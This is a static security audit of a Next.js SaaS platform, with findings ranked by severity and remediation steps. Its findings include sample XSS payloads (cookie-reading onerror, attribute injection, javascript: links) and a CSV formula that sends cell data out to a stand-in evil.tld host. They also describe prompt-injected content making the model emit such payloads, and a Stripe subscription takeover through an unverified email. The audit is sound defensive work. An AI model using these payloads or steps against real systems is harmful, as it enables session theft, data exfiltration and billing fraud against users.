# Security Audit — swarms-cloud-platform

**Date:** 2026-07-27
**Scope:** Full source review of the Next.js 15 App Router application — `middleware.ts`, `app/api/**`, `app/**` pages, `lib/**`, `components/**`, config files, and dependency tree. Commit at time of review: `deb48e6` (branch `main`, clean tree).
**Method:** Manual code review of every route handler, auth/session path, billing path, and rendering sink, plus `pnpm audit`. No dynamic testing or penetration testing was performed against a running deployment.

---

## Summary

| # | Severity | Finding | Location |
|---|----------|---------|----------|
| 1 | **High** | XSS via unsanitized rendering of agent output | `components/outputs/ExecutionCard.tsx` |
| 2 | **High** | Stripe customer matched by unverified email → subscription takeover + billing-data disclosure | `app/api/billing/sync/route.ts`, `app/api/billing/history/route.ts` |
| 3 | **High** | 18 known-vulnerable dependency advisories (12 high), incl. Next.js SSRF via rewrites | `package.json` / lockfile |
| 4 | **Medium** | No Content-Security-Policy header | `next.config.js` |
| 5 | **Medium** | Sign-out does not clear all user-scoped `localStorage` | `lib/auth/client-storage.ts` |
| 6 | **Medium** | Auth middleware fails open on error and on missing env | `lib/supabase/middleware.ts` |
| 7 | **Medium** | Swarms API keys stored in plaintext and readable in full server-side | `lib/api/server-api-key.ts` + DB schema |
| 8 | **Medium** | `NEXT_PUBLIC_SWARMS_API_KEY` is documented and locally set — it would be inlined into the browser bundle | `.env.example`, `secretive/.env` |
| 9 | **Medium** | No rate limiting or spend control on expensive authenticated proxy routes | `app/api/agents`, `swarm`, `graph-workflow`, `prompt-generator` |
| 10 | **Low** | `Cache-Control: public` on an authenticated response | `app/api/models/route.ts` |
| 11 | **Low** | CSV formula injection in exports | `lib/utils/csv.ts` |
| 12 | **Low** | No Origin/CSRF check on state-changing routes (mitigated by SameSite) | `app/api/**` POST/DELETE handlers |
| 13 | **Low** | Unvalidated path segment interpolated into a middleware rewrite | `middleware.ts` |
| 14 | **Low** | Live secrets present in working-tree env files | `.env`, `.env.local`, `secretive/.env` |
| 15 | **Info** | User identifiers and upstream errors written to server logs | multiple |

---

## 1. High — XSS via unsanitized rendering of agent output

**Location:** `components/outputs/ExecutionCard.tsx:14-113` (`formatMarkdown`), rendered at line 288 via `dangerouslySetInnerHTML`. Reached from `components/outputs/OutputsPanel.tsx:84`.

`formatMarkdown` is a hand-rolled Markdown-to-HTML converter. It defines an `escapeHtml` helper and applies it to headings, list items, and plain lines — but three paths bypass it:

**(a) Fenced code blocks are never escaped** (`ExecutionCard.tsx:40`):

```ts
processed.push(`<pre …><code …>${codeBlock.join('\n')}</code></pre>`);
```

`codeBlock` holds raw input lines. Agent output containing:

<pre>
```
&lt;/code&gt;&lt;/pre&gt;&lt;img src=x onerror=alert(document.cookie)&gt;
```
</pre>

breaks out of the `<code>` element and executes.

**(b) Link URLs are placed into an attribute without quote escaping** (`ExecutionCard.tsx:90`):

```ts
processedLine.replace(/\[([^\]]+)\]\(([^)]+)\)/g,
  '<a href="$2" class="…" target="_blank" rel="noopener noreferrer">$1</a>');
```

`escapeHtml` escapes `&`, `<`, `>` but **not** `"`. Input `[x](" onmouseover="alert(1))` yields `<a href="" onmouseover="alert(1)" …>` — attribute-injection XSS.

**(c) `javascript:` URLs are not filtered.** `[click me](javascript:alert(1))` produces a working `javascript:` link.

**Impact.** The rendered content is model output returned from `/api/agents`, `/api/swarm`, and `/api/graph-workflow`. An attacker does not need direct access to the victim's account: any prompt-injection payload reaching the model (a poisoned document, a scraped web page, a shared workflow definition, a tool result) can cause it to emit these strings. Execution happens in the victim's authenticated origin, where session cookies, the API-keys page, and every `/api/*` route are reachable. There is no CSP to contain it (finding #4).

**Remediation.** Replace the hand-rolled converter with a maintained renderer plus sanitizer (`marked`/`markdown-it` + `DOMPurify`, or `react-markdown` with raw HTML disabled). If the custom function is kept as an interim fix: escape `codeBlock` contents, extend `escapeHtml` to cover `"` and `'`, and allowlist link schemes to `https:`/`http:`/`mailto:` before interpolating into `href`.

---

## 2. High — Stripe customer matched by unverified email

**Location:** `app/api/billing/sync/route.ts:40` and `app/api/billing/history/route.ts:24`.

Both routes resolve the caller's Stripe customer purely by email equality:

```ts
const customers = await stripe.customers.list({ email: user.email, limit: 5 });
```

`/api/billing/sync` then calls `applySubscription(admin, chosen, user.id)`, which writes `users.tier` for the **caller's** user id from the **matched customer's** subscription (`lib/billing/service.ts:29,44`). `/api/billing/history` returns that customer's full subscription list and invoices, including `hosted_invoice_url` — links that render a real invoice with billing details.

Nothing in the code checks that the caller's email address is verified. `getAuthedUser()` (`lib/billing/auth.ts`) returns the Supabase user without inspecting `email_confirmed_at`, and the checkout path deliberately uses a stronger binding (`client_reference_id` + `subscription_data.metadata.supabase_user_id`, `app/api/billing/checkout/route.ts:51-55`) that these two routes then bypass.

**Impact.** If a user account can exist with an unconfirmed email — Supabase's "Confirm email" setting is project configuration and is not visible in this repo — then registering `victim@example.com` and calling `POST /api/billing/sync` grants the attacker the victim's paid tier, and `GET /api/billing/history` discloses the victim's subscription amounts, invoice numbers, and hosted invoice URLs. Even with email confirmation enforced, the email is a mutable identifier: a customer who changes their Stripe or Supabase email loses or gains entitlement based on string equality rather than a stable customer id.

**Verify first:** check whether email confirmation is required in the Supabase project. If it is off, treat this as actively exploitable.

**Remediation.** Persist `stripe_customer_id` on the user row at checkout (the session already carries `client_reference_id`) and look up by that id in both routes. If email matching must remain as a fallback, gate it on `user.email_confirmed_at` being set, and prefer customers whose subscription metadata `supabase_user_id` matches the caller.

---

## 3. High — Known-vulnerable dependencies

`pnpm audit` reports **18 advisories (12 high, 6 moderate)**. Notable ones affecting this app directly:

| Package | Installed | Patched | Issue |
|---|---|---|---|
| `next` | 15.5.19 | ≥ 15.5.21 | SSRF via rewrites with attacker-controlled destination hostname; SSRF in Server Actions; DoS in App Router Server Actions; cache confusion of response bodies; unauthenticated disclosure of internal Server Function endpoints |
| `postcss` | ≤ 8.5.17 | ≥ 8.5.18 | Path traversal / arbitrary `.map` file disclosure via `sourceMappingURL`; XSS via unescaped `</style>` |
| `sharp` | < 0.35.0 | ≥ 0.35.0 | Inherited libvips CVEs |
| `js-yaml`, `brace-expansion` | — | — | CPU-exhaustion DoS |

The Next.js **SSRF-via-rewrites** advisory is worth particular attention here because `middleware.ts:12-14` performs a rewrite — see finding #13.

Note that `.github/workflows/ci.yml:28` runs `pnpm audit --audit-level=high`, so CI on `main` should currently be failing on this. Confirm whether it is being skipped or ignored.

**Remediation.** `pnpm update next@^15.5.21 postcss@^8.5.18` and re-run `pnpm audit`; refresh transitive dev-tool deps.

---

## 4. Medium — No Content-Security-Policy

**Location:** `next.config.js:18-38`.

The `headers()` block sets HSTS, `X-Content-Type-Options`, `Referrer-Policy`, `X-Frame-Options: DENY`, and `Permissions-Policy` — a good baseline — but there is no `Content-Security-Policy`. CSP is the control that would have blunted finding #1 into a non-event.

**Remediation.** Add a CSP. The app uses three inline `<script>` blocks (`app/layout.tsx:153-170`, the theme-init script and JSON-LD) plus JSON-LD in `app/learn-more/page.tsx` and `components/seo/JsonLd.tsx`, so a nonce-based policy via middleware is the correct shape:

```
default-src 'self'; script-src 'self' 'nonce-<per-request>'; style-src 'self' 'unsafe-inline';
img-src 'self' data: https:; connect-src 'self' https://*.supabase.co https://api.swarms.world;
frame-ancestors 'none'; base-uri 'self'; object-src 'none'
```

Roll out in `Content-Security-Policy-Report-Only` first.

---

## 5. Medium — Sign-out leaves user data in localStorage

**Location:** `lib/auth/client-storage.ts:10-15`.

The file states its own intent clearly: these keys "must be wiped on sign-out so the next account that signs in on the same browser does not inherit them." The list is:

```ts
const USER_SCOPED_KEYS = ['agent-store', 'prompt-architect-history', 'recentApps', 'onboarding-store'];
```

Two persisted zustand stores holding user content are missing:

- **`config-store`** (`lib/store/config-store.ts:63`) — `savedConfigs`, each containing a full `AgentConfig` including `system_prompt`.
- **`workflow-store`** (`lib/store/workflow-store.ts:50`) — `savedWorkflows`, each containing nodes, edges, and the stored `result: GraphWorkflowOutput`, i.e. prior execution output.

`clearUserScopedStorage()` is correctly invoked from both sign-out paths (`app/settings/page.tsx:35`, `components/layout/AccountMenu.tsx:44`), so this is purely an incomplete list.

**Impact.** On a shared or kiosk browser, the next person to sign in sees the previous user's saved agent configurations, system prompts, saved workflows, and workflow execution results.

**Remediation.** Add `'config-store'` and `'workflow-store'` to `USER_SCOPED_KEYS`. Better: enumerate `localStorage` keys and remove everything except an explicit allowlist (`ui-store`), so future stores are covered by default.

---

## 6. Medium — Auth middleware fails open

**Location:** `lib/supabase/middleware.ts:27-29` and `:68-70`.

```ts
if (!url || !anonKey) {
  return NextResponse.next({ request });   // no env → every page public
}
…
} catch {
  // Auth check failed; let the request through.
}
```

Both branches allow the request to proceed unauthenticated. The `catch` wraps `supabase.auth.getUser()`, so a Supabase outage, a network timeout, or a DNS failure disables the page-level auth gate for the duration.

This is partially compensated: every `/api/*` route re-verifies the session itself (verified across all 22 route handlers), and `isApi` requests skip the gate by design. So the exposure is limited to server-rendered page shells rather than data. But a misconfigured deployment missing `NEXT_PUBLIC_SUPABASE_URL` silently serves the entire authenticated surface to anonymous visitors with no error.

**Remediation.** Fail closed: on a caught error for a non-public, non-API path, redirect to `/login` (optionally with a "try again" notice). Treat missing Supabase env as a hard startup failure rather than a silent pass-through.

---

## 7. Medium — API keys stored in plaintext

**Location:** `lib/api/server-api-key.ts:7-10, 29-36`; table `swarms_cloud_api_keys`.

`generateApiKey()` uses `crypto.randomBytes(32)` — cryptographically sound. But the key is inserted verbatim and read back verbatim on every request: `resolveApiKey()` selects the raw `key` column on each API call, and `app/api/token-usage/route.ts:109-113` selects raw keys to join against logs.

The presentation layer is handled correctly (`maskKey` at `app/api/api-keys/route.ts:13-16`; the full key is returned exactly once at creation), so this is a storage-and-blast-radius issue, not a disclosure bug: anyone with read access to the database or a SQL-injection foothold in any consumer of this table obtains every user's live upstream credential in usable form.

Note also that these keys authenticate against the external Swarms API, so a shared schema means the platform DB is a single point of compromise for upstream billing/spend.

**Remediation.** This is a design change and needs upstream coordination: store `sha256(key)` plus a short display prefix, and have the upstream API verify hashes. If the upstream API requires the plaintext, encrypt the column at rest with a KMS-held key and keep decryption on a narrow server path. In the interim, ensure RLS on `swarms_cloud_api_keys` denies all access to the `anon` and `authenticated` roles (the app reaches it only via the service-role client, so RLS can be maximally strict), and add key rotation/expiry.

---

## 8. Medium — `NEXT_PUBLIC_SWARMS_API_KEY` is a footgun and is currently populated

**Location:** `.env.example:3`, `secretive/.env`.

`.env.example` instructs operators to set:

```
NEXT_PUBLIC_SWARMS_API_KEY=""
```

Any `NEXT_PUBLIC_*` variable is inlined into the JavaScript bundle shipped to every browser. `secretive/.env` currently holds a **67-character value** for this variable — the same length as the `SWARMS_API_KEY` beside it, consistent with a live key.

No source file reads `NEXT_PUBLIC_SWARMS_API_KEY` (verified by grep across `app/`, `lib/`, `components/`, `tests/`), so it is not being embedded today. But it is documented as expected configuration, which means an operator following `.env.example` will populate it, and the first code change that reads it publishes it. The architecture is otherwise deliberate about avoiding this — `lib/api/server-api-key.ts:86-91` documents exactly why there is no shared-key fallback.

**Remediation.** Delete the `NEXT_PUBLIC_SWARMS_API_KEY` line from `.env.example`. Rotate the key in `secretive/.env` if that file was ever loaded by a build. Consider a lint rule or build-time check rejecting `NEXT_PUBLIC_` names containing `KEY`/`SECRET`/`TOKEN` other than the Supabase anon key.

---

## 9. Medium — No rate limiting or spend control on proxy routes

**Location:** `app/api/agents/route.ts`, `app/api/swarm/route.ts`, `app/api/graph-workflow/route.ts`, `app/api/prompt-generator/route.ts`.

All four are authenticated (good) and validate presence of required fields, but there is no per-user request throttle, no concurrency cap, and no bound on request size or on `agents[]` array length. `/api/graph-workflow` accepts an arbitrarily large agent array; `/api/swarm` accepts an arbitrary `SwarmSpec`. Each call spends real credits against the user's upstream account.

The upstream Swarms API enforces its own rate limits (surfaced via `/api/rate-limits`), so this is not unbounded — but a compromised or careless session can burn a user's balance as fast as the network allows, and the application has no independent circuit breaker.

The read-only routes are better protected: `/api/credits`, `/api/logs`, `/api/rate-limits`, `/api/metrics/summary` all use per-user in-memory caches with 60–120s TTLs. Note those caches are per-instance and unbounded except in `/api/token-usage` (which caps at `MAX_CACHE_ENTRIES = 200`, `app/api/token-usage/route.ts:14-27`) — on a long-lived multi-tenant instance, `cache` in `app/api/credits/route.ts:15`, `logs/route.ts:11`, `rate-limits/route.ts:11`, `metrics/summary/route.ts:11`, `models/route.ts:14`, `swarms/route.ts:14`, and `agents/list/route.ts:11` grows with user count and never evicts. That is a memory-exhaustion concern rather than a data-exposure one.

**Remediation.** Add per-user token-bucket rate limiting in front of the four execution routes (Upstash Redis or Supabase-backed), cap request body size and `agents[]` length, and apply the `MAX_CACHE_ENTRIES` eviction pattern uniformly to all the in-memory caches.

---

## 10. Low — `Cache-Control: public` on an authenticated response

**Location:** `app/api/models/route.ts:65, 79`.

```ts
'Cache-Control': `public, max-age=${TEN_HOURS_SECONDS}`,
```

The route requires a resolved API key (`resolveApiKey()` returns null for anonymous callers → 401), so the response is authenticated. Marking it `public` permits a shared cache or CDN to store it and serve it to callers who would otherwise get a 401.

The payload is the global model catalog — identical for all users — so the confidentiality impact is minimal. It is inconsistent with the sibling route `/api/swarms`, which correctly uses `private` for the same class of data (`app/api/swarms/route.ts:39, 53`).

**Remediation.** Change to `private, max-age=36000` for consistency, or make the catalog route genuinely public and drop the auth requirement.

---

## 11. Low — CSV formula injection in exports

**Location:** `lib/utils/csv.ts:7-12`.

`escapeField` implements RFC 4180 quoting correctly, but does not neutralize spreadsheet formula prefixes. A field beginning with `=`, `+`, `-`, `@`, tab, or CR is interpreted as a formula by Excel, LibreOffice, and Google Sheets on open.

Exported rows include `agent` names derived from upstream log data (`app/api/token-usage/route.ts:158`, sourced from `swarms_api_logs.data.name`) and API key names, which are user-supplied (`app/api/api-keys/route.ts:95`, capped at 100 chars but otherwise unvalidated). A user who names a key `=HYPERLINK("https://evil.tld?d="&A1,"click")` produces a malicious cell in their own export — and in any export an operator generates from the same data.

**Remediation.** In `escapeField`, prefix a single quote (or a tab) when the value starts with `=`, `+`, `-`, `@`, `\t`, or `\r`.

---

## 12. Low — No Origin/CSRF check on state-changing routes

**Location:** all POST/DELETE handlers under `app/api/**`.

Route handlers authenticate via the Supabase session cookie and do not verify `Origin`/`Referer`. `request.json()` parses the body regardless of `Content-Type`, so a cross-origin `fetch` with `Content-Type: text/plain` would be a CORS "simple request" and would not be blocked by a preflight.

**This is currently mitigated**, not exploitable: Supabase SSR auth cookies are `SameSite=Lax` by default, which stops the browser from attaching them to cross-site `fetch`. Server Actions (`lib/auth/actions.ts`) get Next.js's built-in Origin check for free. Responses can't be read cross-origin without CORS headers, so any residual risk is blind state change — e.g. `POST /api/billing/cancel` (which tolerates an empty body, `app/api/billing/cancel/route.ts:30`).

**Remediation.** Defense in depth: add a shared `assertSameOrigin(request)` helper to the mutating routes (`/api/api-keys` POST/DELETE, `/api/billing/*` POST), comparing `Origin` against `request.nextUrl.origin`. Explicitly pin the auth cookie's `SameSite` rather than relying on the library default.

---

## 13. Low — Unvalidated path segment in middleware rewrite

**Location:** `middleware.ts:7-15`.

```ts
const MODEL_DOCS_MD_RE = /^\/models\/(.+)\.md$/;
…
url.pathname = `/api/models/docs/${match[1]}`;
return NextResponse.rewrite(url);
```

`match[1]` is a greedy capture of arbitrary path content, interpolated into the rewrite destination without validation. The rewrite also short-circuits `updateSession`, so it runs before the auth gate.

I was **not** able to construct a working exploit: the destination host is fixed (only `pathname` is reassigned), the target is a GET-only catch-all that uses the value solely as a catalog lookup key (`app/api/models/docs/[...model]/route.ts:25-28`), and traversal attempts normalize to non-existent paths under `/api/models/`. Rating it Low on that basis, but flagging it because it becomes materially more interesting in combination with finding #3 — the Next.js advisory `GHSA-…` for *"SSRF in rewrites via attacker-controlled destination hostname"* applies to this version.

**Remediation.** Validate `match[1]` against the expected model-id shape (e.g. `/^[A-Za-z0-9._\/-]{1,200}$/`) before rewriting, and reject anything containing `..` or an encoded separator. Patching Next.js to ≥ 15.5.21 addresses the underlying rewrite advisory.

---

## 14. Low — Live secrets in working-tree env files

Three env files in the working tree contain populated secrets:

- `.env` and `.env.local` — Supabase URL, anon key, **service-role key** (219 chars), Stripe secret key, webhook secret, price ids.
- `secretive/.env` — all of the above, plus `SWARMS_API_KEY` and `NEXT_PUBLIC_SWARMS_API_KEY`.

**Confirmed not tracked by git.** `git ls-files` returns only `.env.example`, and `.gitignore` covers `.env`, `.env*.local`, and `secretive/`. Git history was not audited for prior accidental commits.

The service-role key is the highest-value item here: it bypasses all RLS on the Supabase project and is what `createAdminClient()` uses to read every user's plaintext API keys (finding #7).

**Remediation.** Keep secrets out of the working tree — use a secrets manager or `vercel env pull` on demand. Run `git log --all -p -- .env .env.local secretive/` (or `gitleaks`) to confirm none of these were ever committed; rotate the service-role and Stripe keys if they were, or if the directory has been shared or backed up.

---

## 15. Info — Logging of user identifiers and upstream errors

`lib/api/server-api-key.ts:39-45, 69-71, 114-116` logs `userId` on key queries, auto-creation, and auth errors. `lib/api/errors.ts:99` logs the complete upstream error object for every failed request. `lib/auth/actions.ts:42` logs full Supabase auth errors (which include the submitted email).

None of this logs a key, password, or token — the design is deliberate and the client-facing sanitization (`sanitizeDetail`, `SAFE_MESSAGE_BY_STATUS`) is genuinely good. But logs land wherever the platform ships them, and email + user-id correlation is personal data under GDPR/CCPA.

**Remediation.** Confirm log retention and access controls meet the privacy policy in `app/privacy/page.tsx`. Consider hashing or truncating identifiers in production log lines.

---

## What the codebase gets right

Called out because these are the places an audit most often finds problems, and they were implemented correctly:

- **Stripe webhook signature verification** — `app/api/billing/webhook/route.ts:31-39` reads the raw body and calls `stripe.webhooks.constructEvent` with `STRIPE_WEBHOOK_SECRET`; it does not trust the event payload before verification, and `runtime = 'nodejs'` is set so the raw body is available.
- **Open-redirect prevention on the auth callback** — `safeNext()` (`app/auth/callback/route.ts:6-10`) rejects anything not starting with a single `/`. I tested the `\`-for-`/` bypass (`/\evil.com`): the WHATWG URL parser normalizes it to a same-origin path `//evil.com`, so it does not escape the origin.
- **No shared API-key fallback** — `resolveApiKey()` (`lib/api/server-api-key.ts:83-91`) refuses to source a key from an env fallback or from a request header, with the reasoning documented inline. This closes an impersonation vector that this class of app very often leaves open.
- **Ownership scoping on key deletion** — `app/api/api-keys/[id]/route.ts:37-57` filters by `user_id` on both the lookup and the update, so IDOR on key revocation is not possible.
- **API keys masked on read; full key returned exactly once** — `app/api/api-keys/route.ts:13-16, 126-131`.
- **`private, no-store` on every user-scoped response**, plus a browser-side `cache: 'no-store'` default in `lib/api/client-fetch.ts` with a documented rationale about cross-session leakage.
- **Every one of the 22 API route handlers independently verifies the session** — the middleware's `isApi` bypass does not leave any route unguarded (verified individually).
- **Model allowlisting** on the prompt generator (`app/api/prompt-generator/route.ts:11-20`) instead of passing a user-supplied model string upstream.
- **No SQL string concatenation, no `eval`, no `new Function`, no `innerHTML`** anywhere in the codebase. All database access goes through the Supabase query builder.
- **Security headers** configured in `next.config.js` (HSTS with preload, nosniff, `X-Frame-Options: DENY`, Referrer-Policy, Permissions-Policy) — CSP is the only significant omission.
- **`pnpm audit --audit-level=high` gates CI** (`.github/workflows/ci.yml:28`).

---

## Suggested order of work

1. Fix the XSS (#1) and add a CSP (#4) — same blast radius, and #4 is the safety net for #1.
2. Determine whether Supabase email confirmation is enforced; if not, treat #2 as an incident and fix the customer-id binding.
3. `pnpm update next postcss` and unblock CI (#3).
4. Two-line fix for the localStorage leak (#5), one-line fixes for CSV escaping (#11) and `.env.example` (#8).
5. Make the middleware fail closed (#6).
6. Plan the API-key hashing migration with the upstream API team (#7) and add rate limiting (#9).

---

*Static review only. No exploitation was attempted against any running system. Findings #2, #7, and #14 depend on configuration outside this repository (Supabase project settings, RLS policies, deployment environment, git history) — verify those before assigning final severity.*
